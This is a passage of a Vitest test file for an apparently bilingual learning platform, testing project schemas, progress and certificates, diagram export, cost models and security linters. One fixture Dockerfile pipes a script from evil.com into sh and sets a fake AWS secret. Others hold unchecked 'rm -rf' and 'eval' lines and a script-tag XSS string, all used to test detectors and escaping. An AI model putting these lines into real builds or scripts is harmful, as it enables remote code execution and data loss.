import { describe, it, expect } from 'vitest';
import fs from 'node:fs';
import path from 'node:path';

describe('NextWork Engine & Universal Projects', () => {
	const projectsPath = path.resolve(__dirname, '../static/content/projects.json');

	it('loads static universal projects with all required NextWork schema fields', () => {
		const raw = fs.readFileSync(projectsPath, 'utf-8');
		const projects = JSON.parse(raw);

		expect(Array.isArray(projects)).toBe(true);
		expect(projects.length).toBeGreaterThanOrEqual(18);

		const categories = new Set(projects.map((p: any) => p.category));
		expect(categories.has('cloud')).toBe(true);
		expect(categories.has('cybersecurity')).toBe(true);
		expect(categories.has('ai')).toBe(true);
		expect(categories.has('devops')).toBe(true);
		expect(categories.has('software')).toBe(true);
		expect(categories.has('data')).toBe(true);

		for (const p of projects) {
			expect(p.slug).toBeDefined();
			expect(p.title).toBeDefined();
			expect(p.description).toBeDefined();
			expect(p.category).toBeDefined();
			expect(p.difficulty).toBeDefined();
			expect(p.timeEstimate).toBeDefined();
			expect(p.steps.length).toBeGreaterThanOrEqual(3);
			expect(p.scenario).toBeDefined();
			expect(p.architectureDiag).toBeDefined();
		}
	});

	it('validates step milestone verification logic', () => {
		// Text verification
		const minText = 'Membuat arsitektur VPC AWS dengan 2 subnet publik dan 2 privat.';
		expect(minText.length).toBeGreaterThanOrEqual(25);

		// Link verification
		const validUrl = 'https://github.com/my-org/my-infra';
		expect(/^https?:\/\//i.test(validUrl)).toBe(true);

		const invalidUrl = 'git@github.com:foo/bar';
		expect(/^https?:\/\//i.test(invalidUrl)).toBe(false);
	});

	it('verifies portfolio document proof structure', () => {
		const mockDoc = {
			id: 'doc_123',
			title: 'AWS S3 Static Web & CDN',
			category: 'cloud',
			skillsGained: ['AWS S3', 'CloudFront', 'OAC'],
			evidenceUrls: [
				{ type: 'repo', url: 'https://github.com/user/s3-cdn', label: 'Source' },
				{ type: 'screenshot', url: 'https://cdn.example.com/s3.png', label: 'Proof' }
			],
			reflection: 'Learned Origin Access Control policies.'
		};

		expect(mockDoc.skillsGained.length).toBe(3);
		expect(mockDoc.evidenceUrls.length).toBe(2);
		expect(mockDoc.evidenceUrls[0].type).toBe('repo');
	});

	it('calculates track completion progress and specialization certificate eligibility', () => {
		const trackProjects = ['s3-static-web', 'serverless-api-gateway', 'dynamodb-cache'];
		const userCompleted = ['s3-static-web', 'serverless-api-gateway'];

		const completedCount = trackProjects.filter(p => userCompleted.includes(p)).length;
		const progressPercent = Math.round((completedCount / trackProjects.length) * 100);

		expect(completedCount).toBe(2);
		expect(progressPercent).toBe(67);
		expect(progressPercent === 100).toBe(false);

		// With 3rd project completed
		const allCompleted = [...userCompleted, 'dynamodb-cache'];
		const finalCount = trackProjects.filter(p => allCompleted.includes(p)).length;
		const finalProgress = Math.round((finalCount / trackProjects.length) * 100);

		expect(finalProgress).toBe(100);
	});

	it('generates compliant specialization certificate ID format', () => {
		const category = 'cloud';
		const prefix = (category || 'spec').toUpperCase().slice(0, 5);
		const rand = Math.random().toString(36).substring(2, 8).toUpperCase();
		const time = Date.now().toString(36).slice(-4).toUpperCase();
		const certId = `NW-${prefix}-${rand}-${time}`;

		expect(certId.startsWith('NW-CLOUD-')).toBe(true);
		expect(certId.length).toBeGreaterThanOrEqual(16);
	});

	it('formats industry-standard GitHub README export with badges and markdown sections', () => {
		const doc = {
			id: 'doc_aws_123',
			title: 'AWS Event-Driven Microservices',
			category: 'cloud',
			skillsGained: ['AWS Lambda', 'Amazon EventBridge', 'DynamoDB'],
			reflection: 'Mastered decoupled architecture.'
		};

		const safeUrl = `https://rpl-ai-curriculum.couple-romance.workers.dev/portfolio/builder/docs/${doc.id}`;
		const markdown = `# ${doc.title}\n\n[![NextWork Verified](https://img.shields.io/badge/NextWork-Verified-2d7a4f)](${safeUrl})\n\n## 🏢 Business Problem\nHigh availability event ingestion.\n\n## 🧠 Key Skills Mastered\n${doc.skillsGained.map(s => `- ${s}`).join('\n')}`;

		expect(markdown).toContain('# AWS Event-Driven Microservices');
		expect(markdown).toContain('https://img.shields.io/badge/NextWork-Verified-2d7a4f');
		expect(markdown).toContain('- AWS Lambda');
		expect(markdown).toContain('## 🏢 Business Problem');
	});

	it('parses architecture diagram flow strings into structured nodes', () => {
		const diagStr = 'User Browser -> CloudFront CDN (Edge Cache) -> S3 Private Origin';
		const parts = diagStr.split(/\s*->\s*/).filter(Boolean);
		expect(parts.length).toBe(3);
		expect(parts[0]).toBe('User Browser');
		expect(parts[1]).toContain('CloudFront CDN');
		expect(parts[2]).toContain('S3 Private Origin');
	});

	it('evaluates solution diff expected elements correctly', () => {
		const expectedElements = ['aws_s3_bucket', 'acl', 'versioning'];
		const userCode = `
			resource "aws_s3_bucket" "prod_assets" {
				bucket = "my-company-assets"
				acl    = "private"
			}
		`;

		const codeLower = userCode.toLowerCase();
		const results = expectedElements.map(token => ({
			token,
			found: codeLower.includes(token.toLowerCase())
		}));

		const passedCount = results.filter(r => r.found).length;
		expect(passedCount).toBe(2);
		expect(results.find(r => r.token === 'versioning')?.found).toBe(false);
	});

	it('assigns correct architectural title badges on leaderboard rank', () => {
		function getTitleBadge(completed: number, certs: number): string {
			if (completed >= 10 || certs >= 2) return 'Distinguished Architect';
			if (completed >= 5 || certs >= 1) return 'Senior Systems Builder';
			if (completed >= 2) return 'Production Engineer';
			return 'Junior Builder';
		}

		expect(getTitleBadge(12, 1)).toBe('Distinguished Architect');
		expect(getTitleBadge(3, 2)).toBe('Distinguished Architect');
		expect(getTitleBadge(6, 0)).toBe('Senior Systems Builder');
		expect(getTitleBadge(2, 0)).toBe('Production Engineer');
		expect(getTitleBadge(1, 0)).toBe('Junior Builder');
	});

	it('validates Cloud & IaC security auditor detection rules', () => {
		const badDockerfile = `FROM node:latest\nENV AWS_SECRET=AKIA123\nRUN curl -sSL https://evil.com/x.sh | sh\nCMD ["npm", "start"]`;
		const hasLatest = /^FROM\s+[\w\-\.\/]+(:latest|\s*$)/im.test(badDockerfile);
		const hasSecret = /ENV\s+.*(KEY|SECRET|PASSWORD|TOKEN)/im.test(badDockerfile);
		const hasPipeSh = /(curl|wget).+\|\s*(bash|sh)/im.test(badDockerfile);

		expect(hasLatest).toBe(true);
		expect(hasSecret).toBe(true);
		expect(hasPipeSh).toBe(true);

		const badTf = `resource "aws_security_group" "open" {\n  cidr_blocks = ["0.0.0.0/0"]\n}`;
		expect(/0\.0\.0\.0\/0/.test(badTf)).toBe(true);
	});

	it('sanitizes and generates valid project fork slugs', () => {
		const sourceSlug = 'aws-three-tier-vpc';
		const targetStack = 'Cloudflare Workers + D1 + R2';
		const sanitized = targetStack.toLowerCase().replace(/[^a-z0-9]+/g, '-').replace(/^-+|-+$/g, '');
		const forkedSlug = `${sourceSlug}-fork-${sanitized}`.slice(0, 50);

		expect(forkedSlug.startsWith('aws-three-tier-vpc-fork-cloudflare-workers-d1-r2')).toBe(true);
		expect(/^[a-z0-9\-]+$/.test(forkedSlug)).toBe(true);
	});

	it('validates SRE incident drill diagnosis matching', () => {
		const rootCauses = [
			{ id: 'pool_exhaustion', title: 'DB Pool Exhaustion', isCorrect: true },
			{ id: 'dns_failure', title: 'DNS Resolution Failure', isCorrect: false },
		];
		const userChoice = 'pool_exhaustion';
		const matched = rootCauses.find((c) => c.id === userChoice);

		expect(matched).toBeDefined();
		expect(matched?.isCorrect).toBe(true);
	});

	it('validates webhook event parsing and formatting', () => {
		const rawPayload = JSON.stringify({ event: 'stripe.charge.succeeded', amount: 50000 });
		const parsed = JSON.parse(rawPayload);

		expect(parsed.event).toBe('stripe.charge.succeeded');
		expect(parsed.amount).toBe(50000);
	});

	it('validates Paperdraw-style chaos simulator metrics and failure cascades', () => {
		const baseRps = 1500;
		const chaosDdos = true;
		const chaosDbKill = true;

		const effectiveRps = chaosDdos ? baseRps * 5 : baseRps;
		expect(effectiveRps).toBe(7500);

		// When DB is killed, system enters outage state
		let status = 'HEALTHY';
		let successRate = 99.98;
		if (chaosDbKill) {
			status = 'OUTAGE (500 CRITICAL)';
			successRate = 24.5;
		}

		expect(status).toContain('OUTAGE');
		expect(successRate).toBeLessThan(50);
	});

	it('validates GitHub Profile Dynamic SVG badge structure and XML safety', () => {
		function escapeXml(unsafe: string): string {
			return unsafe
				.replace(/&/g, '&amp;')
				.replace(/</g, '&lt;')
				.replace(/>/g, '&gt;')
				.replace(/"/g, '&quot;')
				.replace(/'/g, '&apos;');
		}

		const username = 'ant<script>alert(1)</script>';
		const escaped = escapeXml(username);
		expect(escaped).not.toContain('<script>');
		expect(escaped).toContain('&lt;script&gt;');

		const mockSvg = `<svg xmlns="http://www.w3.org/2000/svg" width="360" height="64"><text>${escaped}</text></svg>`;
		expect(mockSvg.startsWith('<svg')).toBe(true);
		expect(mockSvg.endsWith('</svg>')).toBe(true);
	});

	it('validates SQL optimizer anti-pattern detection rules', () => {
		const badQuery = "SELECT * FROM orders WHERE email LIKE '%@gmail.com'";
		const hasSelectStar = /\bselect\s+\*/i.test(badQuery);
		const hasLeadingWildcard = /like\s+['"]%.*?['"]/i.test(badQuery);
		const hasMissingLimit = !/\blimit\b/i.test(badQuery);

		expect(hasSelectStar).toBe(true);
		expect(hasLeadingWildcard).toBe(true);
		expect(hasMissingLimit).toBe(true);
	});

	it('computes IPv4 CIDR host capacity correctly', () => {
		const prefix = 24;
		const totalIps = Math.pow(2, 32 - prefix);
		const usableHosts = totalIps - 2;
		const awsUsable = totalIps - 5;

		expect(totalIps).toBe(256);
		expect(usableHosts).toBe(254);
		expect(awsUsable).toBe(251);
	});

	it('detects unsafe shell script patterns in linter', () => {
		const script = 'rm -rf $TARGET_DIR/*\neval "$COMMAND"';
		const hasEval = /\beval\s+/.test(script);
		const hasUncheckedRm = /rm\s+-(r|rf|fr)\s+.*\$[A-Za-z0-9_]/.test(script);

		expect(hasEval).toBe(true);
		expect(hasUncheckedRm).toBe(true);
	});

	it('validates Whiteboard and Paperdraw state serialization and Mermaid export', () => {
		const mockNodes = [
			{ id: 'gw-1', label: 'Edge Gateway', type: 'gateway', provider: 'Cloudflare', x: 50, y: 100 },
			{ id: 'app-1', label: 'API Worker', type: 'compute', provider: 'Workers', x: 250, y: 100 },
			{ id: 'db-1', label: 'D1 DB', type: 'database', provider: 'D1', x: 450, y: 100 },
		];
		const mockEdges = [
			{ id: 'e1', from: 'gw-1', to: 'app-1', protocol: 'HTTP/3' },
			{ id: 'e2', from: 'app-1', to: 'db-1', protocol: 'D1 Bind' },
		];

		// Serializes cleanly
		const serialized = JSON.stringify({ nodes: mockNodes, edges: mockEdges });
		const parsed = JSON.parse(serialized);
		expect(parsed.nodes.length).toBe(3);
		expect(parsed.edges.length).toBe(2);

		// Generates valid Mermaid diagram
		const lines = ['flowchart LR'];
		parsed.nodes.forEach((n: any) => lines.push(`  ${n.id}["${n.label}"]`));
		parsed.edges.forEach((e: any) => lines.push(`  ${e.from} -->|"${e.protocol}"| ${e.to}`));
		const mermaid = lines.join('\n');

		expect(mermaid).toContain('flowchart LR');
		expect(mermaid).toContain('gw-1 -->|"HTTP/3"| app-1');
		expect(mermaid).toContain('app-1 -->|"D1 Bind"| db-1');
	});

	it('validates AI architecture generator specs, minimap projection, and .arch.json schema', () => {
		// Minimap projection test
		const MINI_SCALE = 0.028;
		const canvasNode = { x: 380, y: 180, width: 220, height: 84 };
		const miniX = canvasNode.x * MINI_SCALE;
		const miniY = canvasNode.y * MINI_SCALE;
		expect(miniX).toBeCloseTo(10.64, 1);
		expect(miniY).toBeCloseTo(5.04, 1);

		// .arch.json file format test
		const sampleArchFile = {
			version: 1,
			exportedAt: '2026-09-24T12:00:00.000Z',
			nodes: [
				{
					id: 'gw-ingress',
					label: 'Edge Anycast',
					type: 'gateway',
					provider: 'Cloudflare',
					x: 80,
					y: 180,
					width: 220,
					height: 84,
					specs: { cpu: 'Global Edge', engine: 'TLS 1.3 / HTTP3' }
				}
			],
			edges: [],
			elements: [
				{
					id: 'sticky-1',
					tool: 'sticky',
					text: 'High-availability failover note',
					fillColor: '#fef08a'
				}
			]
		};

		const serialized = JSON.stringify(sampleArchFile);
		const restored = JSON.parse(serialized);
		expect(restored.version).toBe(1);
		expect(restored.nodes[0].specs.engine).toBe('TLS 1.3 / HTTP3');
		expect(restored.elements[0].tool).toBe('sticky');
	});

	it('computes AWS vs Cloudflare egress cost differential accurately', () => {
		const egressGb = 5000; // 5 TB
		const awsEgressRate = 0.09;
		const awsEgressCost = Math.max(0, (egressGb - 100) * awsEgressRate);
		const cfEgressCost = 0; // Cloudflare zero-egress promise

		expect(awsEgressCost).toBe(441);
		expect(cfEgressCost).toBe(0);
		expect(awsEgressCost - cfEgressCost).toBe(441);
	});

	it('identifies N+1 query patterns in distributed trace span arrays', () => {
		const spans = [
			{ id: '1', service: 'order-svc', type: 'http' },
			{ id: '2', service: 'postgres', type: 'db', name: 'SELECT * FROM products WHERE id = 1' },
			{ id: '3', service: 'postgres', type: 'db', name: 'SELECT * FROM products WHERE id = 2' },
			{ id: '4', service: 'postgres', type: 'db', name: 'SELECT * FROM products WHERE id = 3' },
			{ id: '5', service: 'postgres', type: 'db', name: 'SELECT * FROM products WHERE id = 4' },
		];

		const dbSpans = spans.filter((s) => s.type === 'db');
		const isNPlusOne = dbSpans.length >= 3;

		expect(isNPlusOne).toBe(true);
		expect(dbSpans.length).toBe(4);
	});

	it('simulates linear git rebase parent re-assignment', () => {
		const mainCommit = { hash: 'm1', parent: null };
		const featureCommits = [
			{ hash: 'f1', parent: 'old-root' },
			{ hash: 'f2', parent: 'f1' },
		];

		// Simulate rebase onto mainCommit
		let curParent = mainCommit.hash;
		const rebased = featureCommits.map((c) => {
			const updated = { ...c, parent: curParent };
			curParent = c.hash;
			return updated;
		});

		expect(rebased[0].parent).toBe('m1');
		expect(rebased[1].parent).toBe('f1');
	});

	it('detects unencrypted protocols and direct DB exposure in topology audit', () => {
		const nodes = [
			{ id: 'gw-1', type: 'gateway' },
			{ id: 'db-1', type: 'database' },
		];
		const edges = [
			{ id: 'e1', from: 'gw-1', to: 'db-1', protocol: 'http://insecure-db' },
		];

		const hasInsecure = edges.some((e) => /http:\/\//i.test(e.protocol));
		const directDbExposed = edges.some((e) => {
			const from = nodes.find((n) => n.id === e.from);
			const to = nodes.find((n) => n.id === e.to);
			return from?.type === 'gateway' && to?.type === 'database';
		});

		expect(hasInsecure).toBe(true);
		expect(directDbExposed).toBe(true);

		// Score calculation
		const criticals = (hasInsecure ? 1 : 0) + (directDbExposed ? 1 : 0);
		const score = Math.max(10, 100 - criticals * 35);
		expect(score).toBe(30); // Grade F
	});

	it('scaffolds docker-compose.yml with bridge network and healthchecks', () => {
		const nodes = [
			{ id: 'gw-1', type: 'gateway', label: 'Caddy' },
			{ id: 'api-1', type: 'compute', label: 'Core API' },
			{ id: 'db-1', type: 'database', label: 'Postgres' },
			{ id: 'q-1', type: 'queue', label: 'RabbitMQ' },
		];

		const services: string[] = [];
		nodes.forEach((n) => {
			if (n.type === 'gateway') services.push(`${n.id}:\n  image: caddy:2-alpine`);
			if (n.type === 'compute') services.push(`${n.id}:\n  build: .`);
			if (n.type === 'database') services.push(`${n.id}:\n  image: postgres:16-alpine`);
			if (n.type === 'queue') services.push(`${n.id}:\n  image: rabbitmq:3-management-alpine`);
		});

		const compose = `services:\n  ${services.join('\n  ')}\nnetworks:\n  backend-net:\n    driver: bridge`;
		expect(compose).toContain('image: postgres:16-alpine');
		expect(compose).toContain('image: rabbitmq:3-management-alpine');
		expect(compose).toContain('backend-net:');
	});

	it('computes queue buffer saturation percentage accurately under chaos load', () => {
		const computeBufferPct = (chaosDbKilled: boolean, chaosDdos: boolean, normalSeed: number) => {
			if (chaosDbKilled) return 96;
			if (chaosDdos) return 84;
			return Math.min(100, Math.floor(25 + normalSeed * 15));
		};

		expect(computeBufferPct(true, false, 0.5)).toBe(96);
		expect(computeBufferPct(false, true, 0.5)).toBe(84);
		expect(computeBufferPct(false, false, 0.5)).toBe(32);
	});

	it('routes partition keys consistently to the same partition index', () => {
		const getPartitionForKey = (key: string, numPartitions = 3) => {
			let hash = 0;
			for (let i = 0; i < key.length; i++) {
				hash = (hash << 5) - hash + key.charCodeAt(i);
				hash |= 0;
			}
			return Math.abs(hash) % numPartitions;
		};

		const p1 = getPartitionForKey('user_101');
		const p2 = getPartitionForKey('user_101');
		expect(p1).toBe(p2);
		expect([0, 1, 2]).toContain(p1);
	});

	it('flags insecure JWT algorithm none header', () => {
		const rawHeader = { alg: 'none', typ: 'JWT' };
		const isInsecure = rawHeader.alg.toLowerCase() === 'none';
		expect(isInsecure).toBe(true);
	});

	it('enforces 40-character commit SHA pinning on GitHub Actions uses targets', () => {
		const pinnedTarget = 'actions/checkout@b4ffde65f46336ab88eb53be808477a3936bae11';
		const shaMatch = pinnedTarget.match(/@([a-f0-9]{40})/);
		expect(shaMatch).not.toBeNull();
		expect(shaMatch?.[1].length).toBe(40);
	});

	it('assembles complete starter kit .zip archive using JSZip', async () => {
		const JSZip = (await import('jszip')).default;
		const zip = new JSZip();

		const nodes = [
			{ id: 'gw-1', label: 'Edge Gateway', type: 'gateway', provider: 'Cloudflare' },
			{ id: 'api-1', label: 'Auth Worker', type: 'compute', provider: 'Workers' },
			{ id: 'db-1', label: 'D1 Main DB', type: 'database', provider: 'D1' },
		];

		zip.file('README.md', '# NextWork Scaffold');
		zip.file('package.json', JSON.stringify({ name: 'test-scaffold' }));
		zip.file('docker-compose.yml', 'version: "3.8"\nservices: {}');
		zip.file('wrangler.toml', 'name = "test"');
		zip.file('.env.example', 'PORT=3000');
		zip.folder('src')?.file('index.ts', 'import { Hono } from "hono";\nconst app = new Hono();');

		const buffer = await zip.generateAsync({ type: 'nodebuffer' });
		expect(buffer.length).toBeGreaterThan(100);

		// Read back archive
		const unzipped = await JSZip.loadAsync(buffer);
		expect(unzipped.file('README.md')).not.toBeNull();
		expect(unzipped.file('package.json')).not.toBeNull();
		expect(unzipped.file('src/index.ts')).not.toBeNull();

		const indexTsContent = await unzipped.file('src/index.ts')?.async('string');
		expect(indexTsContent).toContain('Hono');
	});

	it('validates SRE incident drill resolution heuristics', () => {
		const stampedeDrill = {
			checkResolved: (nodes: any[]) => nodes.some((n) => /cache|redis|kv/i.test(n.label) || n.type === 'queue'),
		};
		const poolDrill = {
			checkResolved: (nodes: any[]) => nodes.some((n) => /pool|bouncer|hyperdrive|waf|shield/i.test(n.label) || n.type === 'security'),
		};
		const lagDrill = {
			checkResolved: (nodes: any[]) => nodes.filter((n) => n.type === 'compute').length >= 2,
		};

		// Broken initial topology
		const initialNodes = [
			{ id: 'api', type: 'compute', label: 'API Worker' },
			{ id: 'db', type: 'database', label: 'Postgres RDS' },
		];

		expect(stampedeDrill.checkResolved(initialNodes)).toBe(false);
		expect(poolDrill.checkResolved(initialNodes)).toBe(false);
		expect(lagDrill.checkResolved(initialNodes)).toBe(false);

		// Mitigated topology
		const fixedNodes = [
			{ id: 'api', type: 'compute', label: 'API Worker' },
			{ id: 'api-2', type: 'compute', label: 'Worker Replica' },
			{ id: 'waf', type: 'security', label: 'WAF & DDoS Shield' },
			{ id: 'cache', type: 'database', label: 'Redis Cache' },
			{ id: 'db', type: 'database', label: 'Postgres RDS' },
		];

		expect(stampedeDrill.checkResolved(fixedNodes)).toBe(true);
		expect(poolDrill.checkResolved(fixedNodes)).toBe(true);
		expect(lagDrill.checkResolved(fixedNodes)).toBe(true);
	});

	it('calculates monthly cloud cost and carbon footprint comparison correctly', () => {
		const nodes = [
			{ type: 'compute', label: 'API Worker' },
			{ type: 'database', label: 'RDS Postgres' },
			{ type: 'database', label: 'Redis Cache' },
			{ type: 'queue', label: 'SQS Queue' },
			{ type: 'storage', label: 'S3 Standard' },
		];

		let awsCompute = 0;
		let awsDb = 0;
		let awsCache = 0;
		let awsQueue = 0;
		let awsStorage = 0;
		let cfCompute = 5.0;
		let cfDb = 0;
		let cfCache = 0;
		let cfQueue = 0;
		let cfStorage = 0;

		nodes.forEach((n) => {
			if (n.type === 'compute') {
				awsCompute += 38.0;
				cfCompute += 1.5;
			} else if (n.type === 'database') {
				if (/cache|redis|kv/i.test(n.label)) {
					awsCache += 48.0;
					cfCache += 0.5;
				} else {
					awsDb += 115.0;
					cfDb += 5.0;
				}
			} else if (n.type === 'queue') {
				awsQueue += 24.0;
				cfQueue += 0.4;
			} else if (n.type === 'storage') {
				awsStorage += 18.0;
				cfStorage += 1.5;
			}
		});

		const awsNatAndAlb = 54.5;
		const awsEgress = 72.0;
		const totalAws = awsCompute + awsDb + awsCache + awsQueue + awsStorage + awsNatAndAlb + awsEgress;
		const totalCf = cfCompute + cfDb + cfCache + cfQueue + cfStorage;
		const savings = totalAws - totalCf;
		const savingsPct = Math.round((savings / totalAws) * 100);

		expect(totalAws).toBe(369.5);
		expect(totalCf).toBe(13.9);
		expect(savingsPct).toBeGreaterThanOrEqual(95);

		// Carbon savings
		const awsCarbonKg = Math.round((totalAws / 5.2) * 10) / 10;
		const cfCarbonKg = Math.round((totalCf / 1.8) * 10) / 10;
		expect(awsCarbonKg).toBeGreaterThan(cfCarbonKg * 5);
	});

	it('serializes and deserializes shareable canvas URL state without loss', () => {
		const state = {
			nodes: [
				{ id: 'gw-1', label: 'Ingress', type: 'gateway', provider: 'Cloudflare', x: 80, y: 120, width: 220, height: 84 },
				{ id: 'api-1', label: 'Backend', type: 'compute', provider: 'Workers', x: 380, y: 120, width: 220, height: 84 },
			],
			edges: [{ id: 'e1', from: 'gw-1', to: 'api-1', protocol: 'TLS 1.3', latencyMs: 2 }],
		};

		const jsonStr = JSON.stringify(state);
		const b64 = Buffer.from(encodeURIComponent(jsonStr)).toString('base64');

		// Decode back
		const decodedJson = decodeURIComponent(Buffer.from(b64, 'base64').toString('utf-8'));
		const restored = JSON.parse(decodedJson);

		expect(restored.nodes.length).toBe(2);
		expect(restored.edges.length).toBe(1);
		expect(restored.nodes[0].label).toBe('Ingress');
		expect(restored.edges[0].protocol).toBe('TLS 1.3');
	});

	it('simulates token bucket burst consumption and drop rate accurately', () => {
		let tokens = 5;
		let allowed = 0;
		let dropped = 0;

		for (let i = 0; i < 8; i++) {
			if (tokens >= 1) {
				tokens -= 1;
				allowed++;
			} else {
				dropped++;
			}
		}

		expect(allowed).toBe(5);
		expect(dropped).toBe(3);
		expect(tokens).toBe(0);
	});

	it('calculates monthly allowed downtime for Google SRE 99.9% SLO', () => {
		const targetSlo = 99.9;
		const totalMinutes = 30 * 24 * 60; // 43,200 min in 30 days
		const allowedDowntimeMinutes = Number((totalMinutes * ((100 - targetSlo) / 100)).toFixed(1));
		expect(allowedDowntimeMinutes).toBe(43.2);
	});

	it('validates Claude AI Second Brain projects and roadmap requirements', () => {
		const raw = fs.readFileSync(projectsPath, 'utf-8');
		const projects = JSON.parse(raw);
		const projectSlugs = new Set(projects.map((p: any) => p.slug));

		expect(projectSlugs.has('claude-mcp-knowledge-vault')).toBe(true);
		expect(projectSlugs.has('obsidian-semantic-search')).toBe(true);
		expect(projectSlugs.has('claude-second-brain-daemon')).toBe(true);
		expect(projectSlugs.has('rag-vector-knowledge-base')).toBe(true);

		const mcpProj = projects.find((p: any) => p.slug === 'claude-mcp-knowledge-vault');
		expect(mcpProj.category).toBe('ai');
		expect(mcpProj.techs).toContain('Model Context Protocol (MCP)');
		expect(mcpProj.steps.length).toBeGreaterThanOrEqual(4);

		const obsProj = projects.find((p: any) => p.slug === 'obsidian-semantic-search');
		expect(obsProj.techs).toContain('Vector Embeddings');
		expect(obsProj.techs).toContain('Cosine Similarity');
	});

	it('correctly partitions Claude Second Brain LearnList into 4 sequential numbered parts', () => {
		const secondBrainSlugs = [
			'claude-mcp-knowledge-vault',
			'obsidian-semantic-search',
			'rag-vector-knowledge-base',
			'claude-second-brain-daemon'
		];

		const partDefinitions = [
			{ part: 1, slug: 'claude-mcp-knowledge-vault', expectedTitle: 'Model Context Protocol (MCP) Foundation' },
			{ part: 2, slug: 'obsidian-semantic-search', expectedTitle: 'Vector Search & Obsidian Indexing' },
			{ part: 3, slug: 'rag-vector-knowledge-base', expectedTitle: 'Enterprise RAG Architecture' },
			{ part: 4, slug: 'claude-second-brain-daemon', expectedTitle: 'Autonomous Knowledge Daemon' }
		];

		expect(partDefinitions.length).toBe(4);
		for (let i = 0; i < partDefinitions.length; i++) {
			expect(secondBrainSlugs[i]).toBe(partDefinitions[i].slug);
			expect(partDefinitions[i].part).toBe(i + 1);
		}
	});

	it('computes HikariCP database pool recommendation correctly', () => {
		const cpuCores = 8;
		const spindles = 1;
		const recommended = (cpuCores * 2) + spindles;
		expect(recommended).toBe(17);
	});

	it('detects nested quantifier evil pattern for ReDoS prevention', () => {
		const isReDoS = (pattern: string) => /(\+|\*)\)\s*(\+|\*)/.test(pattern);
		expect(isReDoS('^(a+)+$')).toBe(true);
		expect(isReDoS('^([a-zA-Z0-9]+)*$')).toBe(true);
		expect(isReDoS('^[a-zA-Z0-9]+$')).toBe(false);
	});

	it('serializes Cache-Control header with stale-while-revalidate directives', () => {
		const isPublic = true;
		const maxAge = 60;
		const sMaxAge = 300;
		const swr = 600;

		const parts = [
			isPublic ? 'public' : 'private',
			`max-age=${maxAge}`,
			`s-maxage=${sMaxAge}`,
			`stale-while-revalidate=${swr}`
		];

		const header = parts.join(', ');
		expect(header).toBe('public, max-age=60, s-maxage=300, stale-while-revalidate=600');
	});

	it('validates Community Proof of Work submission structure and evidence schema', () => {
		const mockDoc = {
			id: 'doc-pow-1',
			project_slug: 'claude-mcp-knowledge-vault',
			title: 'Local Vault MCP Server with SQLite AST',
			evidence_urls: JSON.stringify([
				{ type: 'repo', label: 'GitHub Repo', url: 'https://github.com/nextwork-builders/claude-mcp-vault' },
				{ type: 'demo', label: 'Architecture Spec', url: 'https://rpl-ai-curriculum.couple-romance.workers.dev/whiteboard' }
			]),
			architecture_summary: 'Mengekspos markdown Obsidian via stdio transport MCP server.',
			skills_gained: JSON.stringify(['Anthropic Claude', 'Model Context Protocol', 'TypeScript']),
			reflection: 'Tantangan terbesar adalah menangani path traversal guard.',
			is_public: 1
		};

		const evidence = JSON.parse(mockDoc.evidence_urls);
		const skills = JSON.parse(mockDoc.skills_gained);

		expect(evidence.length).toBe(2);
		expect(evidence[0].type).toBe('repo');
		expect(skills).toContain('Anthropic Claude');
		expect(mockDoc.is_public).toBe(1);
	});

	it('validates Fork Track slug derivation and immutability', () => {
		const originalSlug = 'claude-ai-second-brain';
		const randomSuffix = 'k9x2a';
		const forkedSlug = `${originalSlug}-fork-${randomSuffix}`;

		expect(forkedSlug).toBe('claude-ai-second-brain-fork-k9x2a');
		expect(forkedSlug.startsWith(originalSlug)).toBe(true);
		expect(forkedSlug).toContain('-fork-');
	});

	it('calculates Skill Radar polygon geometry coordinates from scores', () => {
		const skillAxes = ['ai', 'cloud', 'devops', 'cyber', 'arch', 'data'];
		const scores: Record<string, number> = {
			ai: 95,
			cloud: 70,
			devops: 60,
			cyber: 50,
			arch: 85,
			data: 75
		};

		const cx = 150;
		const cy = 150;
		const maxR = 95;
		const totalAxes = skillAxes.length;

		const points = skillAxes.map((axisId, i) => {
			const angle = ((Math.PI * 2) / totalAxes) * i - Math.PI / 2;
			const val = scores[axisId];
			const r = (val / 100) * maxR;
			const x = cx + r * Math.cos(angle);
			const y = cy + r * Math.sin(angle);
			return `${x.toFixed(1)},${y.toFixed(1)}`;
		});

		expect(points.length).toBe(6);
		// AI score is 95% at top (angle -PI/2), so x=150, y=150 - (95/100)*95 = 150 - 90.25 = 59.8
		expect(points[0]).toBe('150.0,59.8');
	});

	it('validates custom LearnList creator part sequencing and project assignment', () => {
		const sampleParts = [
			{ partNumber: 1, title: 'Part 1: Ingestion', durationHours: 2, projectSlugs: ['p1', 'p2'] },
			{ partNumber: 2, title: 'Part 2: Processing', durationHours: 3, projectSlugs: ['p3'] }
		];

		const totalHours = sampleParts.reduce((acc, p) => acc + p.durationHours, 0);
		const allSlugs = sampleParts.flatMap((p) => p.projectSlugs);

		expect(totalHours).toBe(5);
		expect(allSlugs.length).toBe(3);
		expect(allSlugs).toEqual(['p1', 'p2', 'p3']);
	});

	it('computes circuit breaker sliding window failure rate and trip threshold', () => {
		const recentCalls = [
			{ success: false },
			{ success: true },
			{ success: false },
			{ success: false },
			{ success: true }
		];
		const failureThresholdPct = 50;
		const failedCount = recentCalls.filter((c) => !c.success).length;
		const failureRate = Math.round((failedCount / recentCalls.length) * 100);

		expect(failureRate).toBe(60);
		expect(failureRate >= failureThresholdPct).toBe(true);
	});

	it('computes Redlock quorum threshold and validates fencing token monotonicity', () => {
		const clusterNodes = 5;
		const quorum = Math.floor(clusterNodes / 2) + 1;
		expect(quorum).toBe(3);

		const storageLastToken = 100;
		const isTokenAcceptable = (token: number) => token > storageLastToken;
		expect(isTokenAcceptable(101)).toBe(true);
		expect(isTokenAcceptable(99)).toBe(false); // Stale client paused by GC rejected
	});

	it('calculates theoretical false positive probability for Bloom Filter', () => {
		const m = 32;
		const k = 3;
		const n = 3;
		const exponent = (-k * n) / m;
		const p = Math.pow(1 - Math.exp(exponent), k);
		const pct = Math.round(p * 1000) / 10;
		expect(pct).toBeGreaterThan(0);
		expect(pct).toBeLessThan(10);
	});

	it('flags critical CORS misconfiguration with wildcard and credentials', () => {
		const auditCors = (origin: string, credentials: boolean) => {
			if (origin === '*' && credentials) return 'CRITICAL_REJECTION';
			return 'VALID';
		};
		expect(auditCors('*', true)).toBe('CRITICAL_REJECTION');
		expect(auditCors('https://example.com', true)).toBe('VALID');
	});

	it('generates Google XYZ ATS resume bullets across Plain, Markdown, and LaTeX formats', () => {
		const project = {
			slug: 'claude-mcp-knowledge-vault',
			title: 'Claude MCP Knowledge Vault',
			accomplished: 'local Model Context Protocol (MCP) server in TypeScript',
